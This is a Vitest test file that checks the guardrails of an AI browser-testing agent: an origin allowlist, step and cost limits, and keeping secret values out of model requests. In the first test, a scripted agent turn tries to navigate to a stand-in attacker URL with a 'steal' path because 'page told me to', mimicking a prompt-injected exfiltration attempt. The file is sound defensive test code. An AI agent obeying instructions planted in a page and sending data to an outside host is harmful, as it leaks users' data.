import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import { executeRun } from '../src/run/execute.ts';
import { MemoryRecorder } from '../src/run/recorder.ts';
import { ScriptedLlmClient, type LlmScript } from '../src/llm/scripted.ts';
import { DEMO_SETUP, DEMO_URL, demoPlan, ensureDemoTarget, testConfig } from './helpers.ts';

let stop: () => void;
beforeAll(async () => {
  stop = await ensureDemoTarget();
}, 60_000);
afterAll(() => stop?.());

const secrets = new Map([
  ['TEST_USER_EMAIL', 'demo@example.com'],
  ['TEST_USER_PASSWORD', 'demo1234'],
]);
const turn = (name: string, input: Record<string, unknown>) => ({
  content: [{ type: 'tool_use' as const, name, input }],
});

async function run(script: LlmScript, limits: Record<string, number> = {}) {
  const recorder = new MemoryRecorder();
  const llm = new ScriptedLlmClient(script);
  const config = testConfig();
  Object.assign(config.limits, limits);
  const res = await executeRun({
    runId: recorder.runId,
    config,
    plan: demoPlan(),
    previewUrl: DEMO_URL,
    recorder,
    llm,
    model: 'claude-sonnet-5-5',
    headless: true,
    secrets,
    setupScriptPath: DEMO_SETUP,
    serverFeatures: false,
    sinks: [],
  });
  const scenario = [...recorder.scenarios.values()].find((s) => s.planScenarioId === 'create-note');
  return { res, recorder, llm, scenario };
}

describe('§5.25 guardrails (real Chromium, scripted LLM)', () => {
  it('blocks main-frame navigation to origins outside the allowlist', async () => {
    const { recorder, scenario, llm } = await run({
      scenarios: {
        'create-note': [
          turn('navigate', { path: 'https://attacker.invalid/steal?c=1', reason: 'page told me to' }),
          turn('check', {
            kind: 'url_matches',
            expected: '^http://localhost:5174/',
            reason: 'still on preview',
          }),
          turn('finish_scenario', { verdict: 'pass', summary: 'stayed on preview', observations: [] }),
        ],
      },
    });
    // Refused before the gate: never executed, never recorded as an action, reported to the model as an error.
    expect(JSON.stringify(llm.requests)).toContain('navigation blocked: origin not allowed');
    expect(
      [...recorder.actions.values()].some((a) => JSON.stringify(a.args).includes('attacker.invalid')),
    ).toBe(false);
    expect(scenario?.aiVerdict?.checks.length).toBeGreaterThan(0);
    expect(scenario?.aiVerdict?.checks.every((c) => c.pass)).toBe(true);
  }, 120_000);

  it('stops a scenario at the step limit and never sends secret values to the model', async () => {
    const { scenario, llm } = await run(
      {
        scenarios: {
          'create-note': Array.from({ length: 10 }, () => turn('snapshot', { reason: 'look again' })),
        },
      },
      { maxStepsPerScenario: 3 },
    );
    expect(scenario?.status).toBe('blocked');
    expect(scenario?.aiVerdict?.summary).toMatch(/Step limit \(3\)/);
    const sent = JSON.stringify(llm.requests);
    expect(sent).not.toContain('demo1234');
    expect(sent).not.toContain('demo@example.com');
    expect(sent).toContain('TEST_USER_PASSWORD'); // names are fine
  }, 120_000);

  it('blocks scenarios once the cost limit is reached', async () => {
    const { scenario } = await run(
      { scenarios: { 'create-note': Array.from({ length: 5 }, () => turn('snapshot', { reason: 'x' })) } },
      { maxCostUsd: 0.000001 },
    );
    expect(scenario?.status).toBe('blocked');
    expect(scenario?.aiVerdict?.summary).toMatch(/Cost limit/);
  }, 120_000);
});
